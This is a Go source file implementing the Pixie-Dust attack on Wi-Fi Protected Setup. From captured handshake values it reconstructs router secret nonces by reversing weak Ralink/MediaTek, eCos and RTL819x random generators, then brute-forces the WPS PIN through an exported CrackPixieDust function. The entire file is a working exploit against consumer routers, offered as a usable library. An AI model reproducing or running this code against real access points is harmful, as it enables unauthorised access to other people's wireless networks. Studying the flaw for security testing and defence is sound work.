package wpa

import (
	"bytes"
	"context"
	"crypto/hmac"
	"crypto/sha256"
	"encoding/binary"
	"errors"
	"fmt"
	"time"
)

// ErrPixieNotFound is returned when none of the Pixie-Dust modes recovered the
// WPS PIN.
var ErrPixieNotFound = errors.New("WPS PIN not found (AP not vulnerable to Pixie-Dust)")

// PixieInput is the captured WPS exchange data needed to recover the PIN
// offline. All byte slices are raw values from M1/M2/M3.
type PixieInput struct {
	PKE     []byte
	PKR     []byte
	EHash1  []byte
	EHash2  []byte
	AuthKey []byte
	ENonce  []byte
	RNonce  []byte
	BSSID   []byte

	// Mode selects the PRNG to attack: "auto" (default), "rt", "ecos",
	// "rtl", "simplest" or "knuth".
	Mode string
	// Start and End bound the RTL819x time seed search (default: now +/- 1 day).
	Start time.Time
	End   time.Time
	// Log, if set, is called with progress messages.
	Log func(format string, args ...any)
}

// PixieResult is the outcome of Pixie-Dust PIN recovery.
type PixieResult struct {
	PIN  string
	Mode string
	ES1  []byte
	ES2  []byte
	Seed uint32
	PSK1 []byte
	PSK2 []byte
}

type pixieCracker struct {
	in    PixieInput
	psks  [10000][]byte
	seen  [10000]bool
	empty []byte
}

func newPixieCracker(in PixieInput) *pixieCracker {
	pc := &pixieCracker{in: in}
	h := hmac.New(sha256.New, in.AuthKey)
	pc.empty = h.Sum(nil)
	return pc
}

func (pc *pixieCracker) psk(half int) []byte {
	if !pc.seen[half] {
		var buf [4]byte
		v := half
		buf[3] = byte('0' + v%10)
		v /= 10
		buf[2] = byte('0' + v%10)
		v /= 10
		buf[1] = byte('0' + v%10)
		v /= 10
		buf[0] = byte('0' + v%10)
		h := hmac.New(sha256.New, pc.in.AuthKey)
		h.Write(buf[:])
		pc.psks[half] = h.Sum(nil)[:WPSPSKLen]
		pc.seen[half] = true
	}
	return pc.psks[half]
}

func (pc *pixieCracker) checkHalf(es, ehash, psk []byte) bool {
	buf := make([]byte, 0, WPSSecretNonceLen+WPSPSKLen+2*WPSPublicKeyLen)
	buf = append(buf, es...)
	buf = append(buf, psk[:WPSPSKLen]...)
	buf = append(buf, pc.in.PKE...)
	buf = append(buf, pc.in.PKR...)
	got := hmacSHA256(pc.in.AuthKey, buf)
	return hmac.Equal(got, ehash)
}

func (pc *pixieCracker) checkEmpty(es, ehash []byte) bool {
	return pc.checkHalf(es, ehash, pc.empty[:WPSPSKLen])
}

// crackFirstHalf returns the 4 ASCII digits of the first PIN half, or "" for
// the empty PIN when ok is true.
func (pc *pixieCracker) crackFirstHalf(es1 []byte) (string, []byte, bool) {
	if pc.checkEmpty(es1, pc.in.EHash1) {
		return "", append([]byte{}, pc.empty[:WPSPSKLen]...), true
	}
	for half := 0; half < 10000; half++ {
		p := pc.psk(half)
		if pc.checkHalf(es1, pc.in.EHash1, p) {
			return fmt.Sprintf("%04d", half), append([]byte{}, p...), true
		}
	}
	return "", nil, false
}

// crackSecondHalf completes the PIN from the first half and E-S2.
func (pc *pixieCracker) crackSecondHalf(first string, es2 []byte) (string, []byte, bool) {
	if first == "" && pc.checkEmpty(es2, pc.in.EHash2) {
		return "", append([]byte{}, pc.empty[:WPSPSKLen]...), true
	}
	firstNum := 0
	for _, r := range first {
		firstNum = firstNum*10 + int(r-'0')
	}
	for second := 0; second < 1000; second++ {
		checksum := wpsPinChecksum(uint32(firstNum*1000 + second))
		full := second*10 + int(checksum)
		p := pc.psk(full)
		if pc.checkHalf(es2, pc.in.EHash2, p) {
			return fmt.Sprintf("%04d", full), append([]byte{}, p...), true
		}
	}
	// PINs without a valid checksum digit are possible on some devices.
	for second := 0; second < 10000; second++ {
		if wpsPinValid(uint32(firstNum*10000 + second)) {
			continue
		}
		p := pc.psk(second)
		if pc.checkHalf(es2, pc.in.EHash2, p) {
			return fmt.Sprintf("%04d", second), append([]byte{}, p...), true
		}
	}
	return "", nil, false
}

func (pc *pixieCracker) crack(es1, es2 []byte, mode string) *PixieResult {
	first, psk1, ok := pc.crackFirstHalf(es1)
	if !ok {
		return nil
	}
	second, psk2, ok := pc.crackSecondHalf(first, es2)
	if !ok {
		return nil
	}
	return &PixieResult{
		PIN:  first + second,
		Mode: mode,
		ES1:  append([]byte{}, es1...),
		ES2:  append([]byte{}, es2...),
		PSK1: psk1,
		PSK2: psk2,
	}
}

func wpsPinChecksum(pin uint32) uint32 {
	var accum uint32
	for pin > 0 {
		accum += 3 * (pin % 10)
		pin /= 10
		accum += pin % 10
		pin /= 10
	}
	return (10 - accum%10) % 10
}

func wpsPinValid(pin uint32) bool {
	return wpsPinChecksum(pin/10) == pin%10
}

// Ralink LFSR PRNG (RT2860/RT3070, MediaTek and Cisco/Linksys clones).
type ralinkRandState struct {
	sreg uint32
}

func (s *ralinkRandState) next() byte {
	var r byte
	for i := 0; i < 8; i++ {
		if s.sreg&1 != 0 {
			s.sreg = ((s.sreg ^ 0x80000057) >> 1) | 0x80000000
			r = (r << 1) | 1
		} else {
			s.sreg >>= 1
			r <<= 1
		}
	}
	return r
}

func ralinkRestore(state *ralinkRandState, r byte) {
	for i := 0; i < 8; i++ {
		result := r & 1
		r >>= 1
		if result != 0 {
			state.sreg = ((state.sreg << 1) ^ 0x80000057) | 0x00000001
		} else {
			state.sreg <<= 1
		}
	}
}

func (s *ralinkRandState) backwards() byte {
	var r byte
	for i := 0; i < 8; i++ {
		var result byte
		if s.sreg&0x80000000 != 0 {
			s.sreg = ((s.sreg << 1) ^ 0x80000057) | 0x00000001
			result = 1
		} else {
			s.sreg <<= 1
		}
		r |= result << i
	}
	return r
}

func (pc *pixieCracker) tryRT() *PixieResult {
	var prng ralinkRandState
	for i := len(pc.in.ENonce) - 1; i >= 0; i-- {
		ralinkRestore(&prng, pc.in.ENonce[i])
	}
	saved := prng.sreg
	var test [WPSNonceLen]byte
	for i := 0; i < WPSNonceLen; i++ {
		test[i] = prng.next()
	}
	if !bytes.Equal(test[:], pc.in.ENonce) {
		return nil
	}

	// E-S2 then E-S1 were generated before E-Nonce.
	prng.sreg = saved
	var es2, es1 [WPSSecretNonceLen]byte
	for i := WPSSecretNonceLen - 1; i >= 0; i-- {
		es2[i] = prng.backwards()
	}
	for i := WPSSecretNonceLen - 1; i >= 0; i-- {
		es1[i] = prng.backwards()
	}
	if res := pc.crack(es1[:], es2[:], "rt"); res != nil {
		res.Seed = saved
		return res
	}

	// Some firmware generates E-S1/E-S2 after the nonce instead.
	prng.sreg = saved
	for i := 0; i < WPSNonceLen; i++ {
		prng.next()
	}
	for i := 0; i < WPSSecretNonceLen; i++ {
		es1[i] = prng.next()
	}
	for i := 0; i < WPSSecretNonceLen; i++ {
		es2[i] = prng.next()
	}
	if res := pc.crack(es1[:], es2[:], "rt"); res != nil {
		res.Seed = saved
		return res
	}
	return nil
}

// eCos PRNGs.
func ecosRandSimplest(seed *uint32) uint32 {
	*seed = *seed*1103515245 + 12345
	return *seed
}

func ecosRandSimple(seed *uint32) uint32 {
	s := *seed
	s = s*1103515245 + 12345
	uret := s & 0xffe00000
	s = s*1103515245 + 12345
	uret += (s & 0xfffc0000) >> 11
	s = s*1103515245 + 12345
	uret += (s & 0xfe000000) >> (11 + 14)
	*seed = s
	return uret
}

func ecosRandKnuth(seed *uint32) uint32 {
	const (
		mm = 2147483647
		aa = 48271
		qq = 44488
		rr = 3399
	)
	*seed = aa*(*seed%qq) - rr*(*seed/qq)
	if *seed&0x80000000 != 0 {
		*seed += mm
	}
	return *seed
}

func (pc *pixieCracker) tryEcosSimple(ctx context.Context) *PixieResult {
	if len(pc.in.ENonce) != WPSNonceLen {
		return nil
	}
	known := uint32(pc.in.ENonce[0]) << 25
	for counter := uint32(0); counter < 0x02000000; counter++ {
		if counter&0xfffff == 0 {
			select {
			case <-ctx.Done():
				return nil
			default:
			}
		}
		seed := known | counter
		match := true
		for i := 1; i < WPSNonceLen; i++ {
			if byte(ecosRandSimple(&seed)&0xff) != pc.in.ENonce[i] {
				match = false
				break
			}
		}
		if !match {
			continue
		}
		es1 := make([]byte, WPSSecretNonceLen)
		for i := range es1 {
			es1[i] = byte(ecosRandSimple(&seed) & 0xff)
		}
		es2 := make([]byte, WPSSecretNonceLen)
		for i := range es2 {
			es2[i] = byte(ecosRandSimple(&seed) & 0xff)
		}
		res := pc.crack(es1, es2, "ecos-simple")
		if res != nil {
			res.Seed = known | counter
		}
		return res
	}
	return nil
}

func (pc *pixieCracker) tryEcosLoop(ctx context.Context, knuth bool) *PixieResult {
	gen := ecosRandSimplest
	name := "ecos-simplest"
	if knuth {
		gen = ecosRandKnuth
		name = "ecos-knuth"
	}
	for seed := uint32(0); ; seed++ {
		if seed&0xfff == 0 {
			select {
			case <-ctx.Done():
				return nil
			default:
			}
		}
		s := seed
		match := true
		for i := 0; i < WPSNonceLen; i++ {
			if byte(gen(&s)&0xff) != pc.in.ENonce[i] {
				match = false
				break
			}
		}
		if match {
			es1 := make([]byte, WPSSecretNonceLen)
			for i := range es1 {
				es1[i] = byte(gen(&s) & 0xff)
			}
			es2 := make([]byte, WPSSecretNonceLen)
			for i := range es2 {
				es2[i] = byte(gen(&s) & 0xff)
			}
			res := pc.crack(es1, es2, name)
			if res != nil {
				res.Seed = seed
			}
			return res
		}
		if seed == 0xffffffff {
			return nil
		}
	}
}

// RTL819x glibc-style random generator.
var glibcSeedTbl = [34]uint32{
	0x0128e83b, 0x00dafa31, 0x009f4828, 0x00f66443, 0x00bee24d, 0x00817005, 0x00cb918f,
	0x00a64845, 0x0069c3cf, 0x00a76dbd, 0x0090a848, 0x0057025f, 0x0089126c, 0x007d9a8f,
	0x0048252a, 0x006fb2d4, 0x006ccc15, 0x003c5744, 0x005a998f, 0x005df917, 0x0032ed77,
	0x00492688, 0x0050e901, 0x002b5f57, 0x003acd0b, 0x00456b7a, 0x0025413d, 0x002f11f4,
	0x003b564d, 0x00203f14, 0x002589fc, 0x003283f8, 0x001c17e4, 0x001dd823,
}

func glibcFold(seed uint32) uint32 {
	p := uint64(16807) * uint64(seed)
	p = (p >> 31) + (p & 0x7fffffff)
	p = (p >> 31) + (p & 0x7fffffff)
	return uint32(p)
}

func glibcFastSeed(seed uint32) uint32 {
	var word0 uint32
	for j := 3; j < 33; j++ {
		word0 += seed * glibcSeedTbl[j]
		seed = glibcFold(seed)
	}
	return (word0 + seed*glibcSeedTbl[33]) >> 1
}

func glibcFastNonce(seed uint32) [4]uint32 {
	var word0, word1, word2, word3 uint32
	for j := 0; j < 31; j++ {
		word0 += seed * glibcSeedTbl[j+3]
		word1 += seed * glibcSeedTbl[j+2]
		word2 += seed * glibcSeedTbl[j+1]
		word3 += seed * glibcSeedTbl[j]
		seed = glibcFold(seed)
	}
	return [4]uint32{word0 >> 1, word1 >> 1, word2 >> 1, word3 >> 1}
}

func rtlNonceFill(seed uint32) []byte {
	var word0, word1, word2, word3 uint32
	for j := 0; j < 31; j++ {
		word0 += seed * glibcSeedTbl[j+3]
		word1 += seed * glibcSeedTbl[j+2]
		word2 += seed * glibcSeedTbl[j+1]
		word3 += seed * glibcSeedTbl[j]
		seed = glibcFold(seed)
	}
	out := make([]byte, 16)
	binary.BigEndian.PutUint32(out[0:4], word0>>1)
	binary.BigEndian.PutUint32(out[4:8], word1>>1)
	binary.BigEndian.PutUint32(out[8:12], word2>>1)
	binary.BigEndian.PutUint32(out[12:16], word3>>1)
	return out
}

func (pc *pixieCracker) tryRTL(ctx context.Context, start, end time.Time) *PixieResult {
	if len(pc.in.ENonce) != WPSNonceLen {
		return nil
	}
	// RTL819x nonces have the top bit clear in every word.
	for _, off := range []int{0, 4, 8, 12} {
		if pc.in.ENonce[off]&0x80 != 0 {
			return nil
		}
	}
	var target [4]uint32
	for i := 0; i < 4; i++ {
		target[i] = binary.BigEndian.Uint32(pc.in.ENonce[i*4 : i*4+4])
	}
	if start.IsZero() {
		start = time.Now().Add(24 * time.Hour)
	}
	if end.IsZero() {
		end = time.Now().Add(-24 * time.Hour)
	}
	high, low := uint32(start.Unix()), uint32(end.Unix())
	if high < low {
		high, low = low, high
	}
	var nonceSeed uint32
	found := false
	for seed := high; ; seed-- {
		if glibcFastSeed(seed) == target[0] && glibcFastNonce(seed) == target {
			nonceSeed = seed
			found = true
			break
		}
		if seed == low || seed == 0 {
			break
		}
		if seed&0xffff == 0 {
			select {
			case <-ctx.Done():
				return nil
			default:
			}
		}
	}
	if !found {
		return nil
	}

	// E-S1 is generated from a seed within +/- 600 seconds of the nonce seed.
	const mode3Tries = 60 * 10
	trySeed := func(seed uint32) *PixieResult {
		es1 := rtlNonceFill(seed)
		first, psk1, ok := pc.crackFirstHalf(es1)
		if !ok {
			return nil
		}
		// E-S2 is generated from a seed at most 10 seconds after E-S1.
		for j := uint32(0); j < 10; j++ {
			es2 := rtlNonceFill(seed + j)
			second, psk2, ok := pc.crackSecondHalf(first, es2)
			if ok {
				return &PixieResult{
					PIN:  first + second,
					Mode: "rtl819x",
					ES1:  es1,
					ES2:  es2,
					Seed: seed,
					PSK1: psk1,
					PSK2: psk2,
				}
			}
		}
		return nil
	}
	for dist := uint32(0); dist <= mode3Tries; dist++ {
		if dist%16 == 0 {
			select {
			case <-ctx.Done():
				return nil
			default:
			}
		}
		if res := trySeed(nonceSeed + dist); res != nil {
			res.Seed = nonceSeed
			return res
		}
		if dist != 0 {
			if res := trySeed(nonceSeed - dist); res != nil {
				res.Seed = nonceSeed
				return res
			}
		}
	}
	return nil
}

// CrackPixieDust attempts to recover the WPS PIN offline by identifying the
// AP's weak PRNG (Ralink/MediaTek, eCos or RTL819x) and brute forcing the PIN
// halves.
func CrackPixieDust(ctx context.Context, in PixieInput) (*PixieResult, error) {
	if len(in.PKE) != WPSPublicKeyLen || len(in.PKR) != WPSPublicKeyLen {
		return nil, errors.New("invalid WPS public keys")
	}
	if len(in.EHash1) != WPSHashLen || len(in.EHash2) != WPSHashLen {
		return nil, errors.New("invalid WPS E-Hash values")
	}
	if len(in.AuthKey) != WPSAuthKeyLen {
		return nil, errors.New("invalid WPS AuthKey")
	}
	if len(in.ENonce) != WPSNonceLen {
		return nil, errors.New("invalid WPS Enrollee Nonce")
	}
	pc := newPixieCracker(in)
	mode := in.Mode
	if mode == "" {
		mode = "auto"
	}
	logf := func(format string, args ...any) {
		if in.Log != nil {
			in.Log(format, args...)
		}
	}

	try := func(res *PixieResult) (*PixieResult, error) {
		if res != nil {
			logf("wps: pixie-dust: PIN %q recovered with mode %s", displayPin(res.PIN), res.Mode)
			return res, nil
		}
		return nil, nil
	}

	switch mode {
	case "rt":
		if res, err := try(pc.tryRT()); res != nil || err != nil {
			return res, err
		}
		return nil, ErrPixieNotFound
	case "ecos", "ecos-simple":
		if res, err := try(pc.tryEcosSimple(ctx)); res != nil || err != nil {
			return res, err
		}
		return nil, ErrPixieNotFound
	case "rtl":
		if res, err := try(pc.tryRTL(ctx, in.Start, in.End)); res != nil || err != nil {
			return res, err
		}
		return nil, ErrPixieNotFound
	case "simplest":
		if res, err := try(pc.tryEcosLoop(ctx, false)); res != nil || err != nil {
			return res, err
		}
		return nil, ErrPixieNotFound
	case "knuth":
		if res, err := try(pc.tryEcosLoop(ctx, true)); res != nil || err != nil {
			return res, err
		}
		return nil, ErrPixieNotFound
	case "auto":
		// Special cases tried by pixiewps before the PRNG modes.
		zeros := make([]byte, WPSSecretNonceLen)
		if res, _ := try(pc.crack(zeros, zeros, "special-zero")); res != nil {
			return res, nil
		}
		nonce := append([]byte{}, in.ENonce...)
		if res, _ := try(pc.crack(nonce, nonce, "special-nonce")); res != nil {
			return res, nil
		}
		logf("wps: pixie-dust: trying RT/MT/CL mode")
		if res, _ := try(pc.tryRT()); res != nil {
			return res, nil
		}
		logf("wps: pixie-dust: trying RTL819x mode")
		if res, _ := try(pc.tryRTL(ctx, in.Start, in.End)); res != nil {
			return res, nil
		}
		logf("wps: pixie-dust: trying eCos simple mode")
		if res, _ := try(pc.tryEcosSimple(ctx)); res != nil {
			return res, nil
		}
		return nil, ErrPixieNotFound
	default:
		return nil, fmt.Errorf("unknown WPS Pixie-Dust mode %q", mode)
	}
}

func displayPin(pin string) string {
	if pin == "" {
		return "<empty>"
	}
	return pin
}
